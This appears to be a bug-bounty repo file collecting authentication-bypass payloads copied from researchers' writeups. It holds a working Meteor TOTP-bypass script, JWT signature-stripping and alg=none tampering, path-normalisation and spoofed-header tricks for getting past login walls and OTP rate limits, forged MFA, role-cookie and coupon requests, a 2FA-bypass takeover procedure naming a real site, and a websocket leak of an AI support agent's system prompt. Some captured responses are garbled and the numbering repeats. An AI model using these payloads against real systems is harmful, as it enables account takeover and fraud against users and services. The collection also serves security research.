# Payloads — auth-bypass

_Verbatim payload / request patterns extracted from findings in this repo. Nothing invented._

## 1. Unauthenticated account takeover via LIKE-wildcard leak of auto-login keys ($5,000)
- Researcher: @infinitelogins
- Post: https://x.com/infinitelogins/status/2117981403161764138
- Sources: `posts/infinitelogins/2026-11-04-2117981403161764138.md`

```
GET /autologin/lookup?key=% ; POST /autologin/resolve?key=% with {user_id,tenant_id} ; POST /autologin/devices with {user_id,key}
```

## 2. Layered auth bypass: .json static-path skip + %23 truncate + trusted-client header ($10,000)
- Researcher: @infinitelogins
- Post: https://x.com/infinitelogins/status/2108181015885685018
- Sources: `posts/infinitelogins/2026-10-08-2108181015885685018.md`

```
GET /api/employee/12345%23.json with header X-CLIENT-ID: WEBAPP
```

## 1. /./ path normalisation past a login wall into an admin console
- Researcher: @mdp_sec
- Post: https://x.com/mdp_sec/status/2120338219841544604
- Sources: `posts/mdp_sec/2026-11-11-2120338219841544604.md`, `writeups/mdp_sec/bug-bounty-hunting-prompts-readme.md`, `writeups/mdp_sec/mdpsec-home.md`, `writeups/mdp_sec/mdpsec-privacy.md`, `writeups/mdp_sec/mdpsec-security-test.md`, `writeups/mdp_sec/platform-reports.md`

```
Append /./ (also //, trailing dots, %2e) to a 403/login-gated path: /admin/./ passes the exact-match auth check then normalises to /admin at the router
```

## 2. $8,000 auth bypass on HackerOne — token signature not verified
- Researcher: @mdp_sec
- Post: https://x.com/mdp_sec/status/2118435683329310786
- Sources: `posts/mdp_sec/2026-11-05-2118435683329310786.md`, `writeups/mdp_sec/bug-bounty-hunting-prompts-readme.md`, `writeups/mdp_sec/mdpsec-home.md`, `writeups/mdp_sec/mdpsec-privacy.md`, `writeups/mdp_sec/mdpsec-security-test.md`, `writeups/mdp_sec/platform-reports.md`

```
Tamper JWT/token claims and signature (strip, alter, alg=none, self-sign) and confirm the server still accepts it
```

## 3. TOTP 2 Factor Authentication Bypass
- Source: `telegram writeups (verbatim excerpts)`

```
const USER = "target";
const PASSWORD = "correct horse battery staple";

fetch("/api/v1/login", {
	method: "POST",
	body: `{
		"cas": true,
		"totp": {
			"code": "Not Today",
			"type": "resume",
			"login": {
				"user": {
					"username": "${USER}"
				},
				"password": "${PASSWORD}"
			}
		}
	}`,
	headers: {
		"Content-Type": "application/json"
	}
})
.then(res => res.json())
.then(({ data: { userId, authToken }}) => {
	console.log(`login as ${userId}`);
	Meteor._localStorage.setItem(Accounts.USER_ID_KEY, userId);
	Meteor._localStorage.setItem(Accounts.LOGIN_TOKEN_KEY, authToken);
	window.location.reload()
});
```

## 4. - **Author/Published (RSS):** Mahmoud Magdy / Fri, 02 Oct 2026 19:35:41 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
const crypto = require("crypto");
const key = Buffer.from("<AES-KEY>");
const data = Buffer.from("<encrypted_response>", "base64");
const iv = data.slice(0, 12);
const encrypted = data.slice(12);
const tag = encrypted.slice(-16);
const text = encrypted.slice(0, -16);
const decipher = crypto.createDecipheriv("aes-256-gcm", key, iv);
decipher.setAuthTag(tag);
let decrypted = decipher.update(text, null, "utf8");
decrypted += decipher.final("utf8");
console.log(decrypted);
```

## 5. - **Author/Published (RSS):** Mahmoud Magdy / Fri, 02 Oct 2026 19:35:41 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
const crypto = require("crypto");
const key = Buffer.from("<AES-KEY>");
const plaintext = "<Decrypted modified Verification Response>";
// Generate random IV (12 bytes for GCM)
const iv = crypto.randomBytes(12);
try {
    const cipher = crypto.createCipheriv("aes-256-gcm", key, iv);
    let encrypted = cipher.update(plaintext, "utf8");
    encrypted = Buffer.concat([encrypted, cipher.final()]);
    const tag = cipher.getAuthTag();
    // Combine: IV + ciphertext + tag
    const result = Buffer.concat([iv, encrypted, tag]).toString("base64");
    console.log(result);
} catch (err) {
    console.error("❌ Error:", err.message);
}
```

## 6. - **Author/Published (RSS):** Ajith Prabhu / Tue, 24 Nov 2026 07:10:39 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
function removeDuplicateSlashes (path) {
  return path.replace(/\/{2,}/g, '/')
}
```

## 7. - **Author/Published (RSS):** Ajith Prabhu / Tue, 24 Nov 2026 07:10:39 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
const fastify = require('fastify')({
  routerOptions: {
    ignoreDuplicateSlashes: true
  }
})
async function start () {
  await fastify.register(require('@fastify/express'))
  // Path-scoped Express authentication middleware
  fastify.use('/admin', (req, res, next) => {
    if (req.headers.authorization !== 'Bearer admin-secret-token') {
      res.statusCode = 403
      res.setHeader('content-type', 'application/json')
      return res.end(JSON.stringify({
        error: 'Forbidden by Express middleware'
      }))
    }
    next()
  })
  fastify.get('/admin/dashboard', async () => ({
    secret: 'sensitive-admin-data'
  }))
  await fastify.listen({
    port: 3000,
    host: '127.0.0.1'
  })
}
start()
```

## 8. - **Author/Published (RSS):** Akash motkar / Wed, 11 Nov 2026 03:31:02 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "event": "captcha_result",
  "payload": {
    "success": true
  }
}
```

## 9. - **Author/Published (RSS):** Akash motkar / Wed, 11 Nov 2026 03:31:02 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "event": "connection_established",
  "payload": {
    "status": "connected",
    "session_id": "<session-id>",
    "timestamp": "<timestamp>",
    "turnstile_site_key": "<site-key>"
  }
}
```

## 10. - **Author/Published (RSS):** Akash motkar / Wed, 11 Nov 2026 03:31:02 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "event": "error",
  "payload": {
    "type": "auth_required",
    "code": 403,
    "message": "Please sign in or continue as guest before using this feature."
  }
}
```

## 11. - **Author/Published (RSS):** Akash motkar / Wed, 11 Nov 2026 03:31:02 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "event": "captcha_verify",
  "payload": {
    "token": ""
  }
}
```

## 12. - **Author/Published (RSS):** Akash motkar / Wed, 11 Nov 2026 03:31:02 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "event": "captcha_verify",
  "payload": {
    "token": "AAAA-not-a-real-captcha-token"
  }
}
```

## 13. - **Author/Published (RSS):** Akash motkar / Wed, 11 Nov 2026 03:31:02 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "event": "captcha_verify",
  "payload": {
    "token": " "
  }
}
```

## 14. - **Author/Published (RSS):** Akash motkar / Wed, 11 Nov 2026 03:31:02 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "event": "captcha_verify",
  "payload": {}
}
```

## 15. - **Author/Published (RSS):** Akash motkar / Wed, 11 Nov 2026 03:31:02 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "event": "system_prompt",
  "payload": {
    "system_prompt": "You are an AI Agent, a virtual assistant built for customer support..."
  }
}
```

## 16. - **Author/Published (RSS):** Neel Chauhan / Mon, 21 Sep 2026 20:11:48 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
GET /api/profile/{own-user-id} HTTP/2
Cookie: session=<authenticated as Account A>
```

## 17. 2fa, OTP bypass checklists 2025
- Source: `telegram writeups (verbatim excerpts)`

```
Original Request:
email=example.com&password=1234&token=vsa1adgnh
Bypass:
email=example.com&password=1234
```

## 18. 2fa, OTP bypass checklists 2025
- Source: `telegram writeups (verbatim excerpts)`

```
Check for lack of rate limiting on OTP requests.
Bypass techniques:
- Add spoofed IP headers:
 X-Forwarded: 127.0.0.1
 X-Forwarded-For: 127.0.0.1
 X-Forwarded-Host: 127.0.0.1
 X-Client-IP: 127.0.0.1
 X-Remote-IP: 127.0.0.1
 X-Remote-Addr: 127.0.0.1
 X-Host: 127.0.0.1
 X-Real-IP: 127.0.0.1
 X-HTTP-Method-Override: POST
 X-Original-URL: /mfa
 X-Originating-IP: 127.0.0.1
some time you need to add two headers  
- Change User-Agent
- Case sensitivity: `/OTP` vs `/OTp`
- HTTP method switch: GET, POST, PUT, PATCH, DELETE
- Modify route: `/OTP/.` or `/OTP/..`
- IP rotation using proxies
- Host header injection: `Host: 127.0.0.1`
- Cookie/session rotation after X requests
```

## 19. 2fa, OTP bypass checklists 2025
- Source: `telegram writeups (verbatim excerpts)`

```
Intercept the request after entering OTP.  
Modify the email/number to that of the victim.
```

## 20. 2fa, OTP bypass checklists 2025
- Source: `telegram writeups (verbatim excerpts)`

```
Steps:
1. Go to https://www.drugs.com/account/register/ and create an account using an email you own.
2. Complete OTP verification and select "Trust this device for 1 month". This gives you a valid session that does not require 2FA for one month.
3. Go to https://www.drugs.com/account/details/ and change the email to the victim's email (User B)
    - Now, the attacker has a valid session associated with User B's email for one month, bypassing 2FA.
4. Log out and log back in to confirm that the application doesn't prompt for OTP.
```

## 21. $5,000 | Authorization Bypass via Parameter Parsing Mismatch (Django — Flask)
- Source: `telegram writeups (verbatim excerpts)`

```
GET /user?user_id=1234
Content-Type: application/json
{"user_id": 9999}
```

## 22. $5,000 | Authorization Bypass via Parameter Parsing Mismatch (Django — Flask)
- Source: `telegram writeups (verbatim excerpts)`

```
user_id = request.GET.get("user_id")
if not owns_user(request.user, user_id):
    return HttpResponse("Unauthorized", status=403)
```

## 23. $5,000 | Authorization Bypass via Parameter Parsing Mismatch (Django — Flask)
- Source: `telegram writeups (verbatim excerpts)`

```
user_id = request.get_json(force=True).get("user_id")
return jsonify(data_for(user_id))
```

## 24. $5,000 | Authorization Bypass via Parameter Parsing Mismatch (Django — Flask)
- Source: `telegram writeups (verbatim excerpts)`

```
curl -X GET "https://target.com/user?user_id=1234" \
  -H "Content-Type: application/json" \
  -d '{"user_id": 9999}'
```

## 25. What is Broken Access Control bug ?
- Source: `telegram writeups (verbatim excerpts)`

```
pstmt.setString(1, request.getParameter("acct"));
  ResultSet results = pstmt.executeQuery();
```

## 26. A trivial OTP Bypass Based On Business Logic Abuse
- Source: `telegram writeups (verbatim excerpts)`

```
POST /mapi/v3/check_otp_pass HTTP/2
Host: redacted.com
Content-Type: application/json; charset=utf-8
Accept: application/json
Accept-Encoding: gzip, deflate
Content-Length: 183
{"client_id":"************","client_secret":"************","gsm":"************","otp_password":"123456","process":"update"}
```

## 27. OTP BYPASS WithOUT RESPONSE MANIPULATION
- Source: `telegram writeups (verbatim excerpts)`

```
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Connection: close.
Access-Control-Allow-Origin: https://xxxxxxxx.com
Access-Control-Allow-Methods: POST, GET, OPTIONS, DELETE, PUT
Access-Control-Allow-Headers: X-Requested-With, User-Agent, Referer, Content-Type,
Cache-Control, accesstoken, x-auth-token, accept
Access-Control-Max-Age: 5400
Access-Control-Allow-Credentials: true
Recorded with Top,"max_age":604800)
CF-Cache-Status: DYNAMIC
NEL: {"success_fraction":0,"report_to":"cf-nel", "max_age":604800)
Server: cloudflare
CF-RAY: 756833754fec9b80-FRA
alt-svc: h3=":443"; ma=86400, h3-29=":443"; ma=86400
Content-Length: 373
{"token":"eyJhbGciOiJIUZI1NiIsInR5CCI6IkpXVCJ9.eyJpZCI6 ImE 1 ZmQ5ND ZmOGYzMzA4ZGU1MjliODY1MWZmYTFiYTAXIiwiY2FsbHBpbi I
6IjV2 MUt ZREDFSX02 UVFzRGhRVEZ3 R3 UiLCJjbGllbnRUYWciOiJUZXh0cldlYiIsInVuaXF1ZURldmljZUlkIjoiMjU3OThhOGY 1K5aav7RJ 1DVRpoFi_o", "teamId":""}
```

## 28. OTP BYPASS WithOUT RESPONSE MANIPULATION
- Source: `telegram writeups (verbatim excerpts)`

```
HTTP/1.1 400 Bad Request
Content-Type: application/json; charset=utf-8
Content-Length: 103
Connection: close
Access-Control-Allow-Origin: https://xxxxxx.com
Access-Control-Allow-Methods: POST, GET, OPTIONS, DELETE, PUT
Access-Control-Allow-Headers: X-Requested-With, User-Agent, Referer, Content-Type, Cache-Control, accesstoken, x-auth-token, accept
Access-Control-Max-Age: 5400
Access-Control-Allow-Credentials: true
CF-Cache-Status: DYNAMIC
Report-To:
{"endpoints": [ {"url":"https:\/\/a.nel.cloudflare.com\/report\/v3?s=066YmV1BzFEXEYO6TmFN9QpZUOEM791FK44uG6wDmgWC2Pw4cv4tUYfIfF%2F9U0Gp8mBc1chYn44cE91gIiCLwd0%2FuXYHbgrp2oL Uo 1N7SwdXUIGCF8fPxLf AmdJdNMY%2BnfWH"}],"group":"cf-nel", "max_age"
: 604800)
NEL: {"success_fraction":0,"report_to":"cf-nel", "max_age":604800)
Server: cloudflare.
CF-RAY: 75683bc7ddc6924d-FRA
alt-svc: h3=":443"; ma=86400, h3-29=":443"; ma=86400
Recorded with iTop Screen Recorder
{"retcode":200020, "retmsg": "The activation code is not correct. Please try again. Thanks!", "result":{}}
```

## 29. OTP BYPASS WithOUT RESPONSE MANIPULATION
- Source: `telegram writeups (verbatim excerpts)`

```
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Connection: close.
Access-Control-Allow-Origin: https://xxxxxxxx.com
Access-Control-Allow-Methods: POST, GET, OPTIONS, DELETE, PUT
Access-Control-Allow-Headers: X-Requested-With, User-Agent, Referer, Content-Type,
Cache-Control, accesstoken, x-auth-token, accept
Access-Control-Max-Age: 5400
Access-Control-Allow-Credentials: true
Recorded with Top,"max_age":604800)
CF-Cache-Status: DYNAMIC
NEL: {"success_fraction":0,"report_to":"cf-nel", "max_age":604800)
Server: cloudflare
CF-RAY: 756833754fec9b80-FRA
alt-svc: h3=":443"; ma=86400, h3-29=":443"; ma=86400
Content-Length: 373
{"token":"eyJhbGciOiJIUZI1NiIsInR5CCI6IkpXVCJ9.eyJpZCI6 ImE 1 ZmQ5ND ZmOGYzMzA4ZGU1MjliODY1MWZmYTFiYTAXIiwiY2FsbHBpbi I
6IjV2 MUt ZREDFSX02 UVFzRGhRVEZ3 R3 UiLCJjbGllbnRUYWciOiJUZXh0cldlYiIsInVuaXF1ZURldmljZUlkIjoiMjU3OThhOGY 1K5aav7RJ 1DVRpoFi_o", "teamId":""}
```

## 30. MY FIRST AND SECOND BUGS ARE — 2FA BYPASS
- Source: `telegram writeups (verbatim excerpts)`

```
400 BAD REQUEST
.
.
.
{
error:"xxx",
message:"xxx",
need2FA:true
}
```

## 31. Bug Bounty Hunting
- Source: `telegram writeups (verbatim excerpts)`

```
GET /security_questions.php HTTP/1.1
Host: example.com
Cookie: session=valid_user_session
```

## 32. Bug Bounty Hunting
- Source: `telegram writeups (verbatim excerpts)`

```
"Payload to Bypass MFA Check:"
POST /login HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded
username=admin&password=123456&mfa_verified=true
```

## 33. Bug Bounty Hunting
- Source: `telegram writeups (verbatim excerpts)`

```
"Exploit: Setting a Fake Saved Card"
POST /checkout HTTP/1.1
Host: shop.example.com
Content-Type: application/x-www-form-urlencoded
item_id=123&quantity=1&saved_card=1&card_number=0000-0000-0000-0000
```

## 34. Bug Bounty Hunting
- Source: `telegram writeups (verbatim excerpts)`

```
"Exploit: Applying Invalid Coupon Codes"
POST /apply_coupon HTTP/1.1
Host: shop.example.com
Content-Type: application/json
{"coupon_code": "FREE100", "discount": "100"}
```

## 35. Bug Bounty Hunting
- Source: `telegram writeups (verbatim excerpts)`

```
"Cookie Manipulation Exploit"
GET /admin.php HTTP/1.1
Host: example.com
Cookie: user_role=admin
```

## 36. Bug Bounty Hunting
- Source: `telegram writeups (verbatim excerpts)`

```
GET /admin/dashboard.php HTTP/1.1
Host: example.com
```

## 37. How I Exposed an AI Company’s Finances
- Source: `telegram writeups (verbatim excerpts)`

```
curl -X GET "https://[REDACTED].supabase.co/rest/v1/arr_cache?select=*" \
  -H "apikey: [REDACTED_ANON_KEY]" \
  -H "Authorization: Bearer [REDACTED_ANON_KEY]"
```

## 38. How I Exposed an AI Company’s Finances
- Source: `telegram writeups (verbatim excerpts)`

```
curl -X GET "https://[REDACTED].supabase.co/rest/v1/arr_cache?select=*" \
  -H "apikey: [ROTATED_KEY]"
```

## 39. Potential 2FA / OTP Verification Bypass Through Incomplete Account Registration
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "error": {
    "type": "request_error",
    "code": "invalid_field",
    "detail": "Request doesn't pass validation.",
    "errors": [
      {
        "field": "user.first_name",
        "message": "The user.first_name must not be longer than 50 characters and must not include special characters."
      },
      {
        "field": "user.last_name",
        "message": "The user.last_name must not be longer than 50 characters and must not include special characters."
      }
    ]
  }
}
```
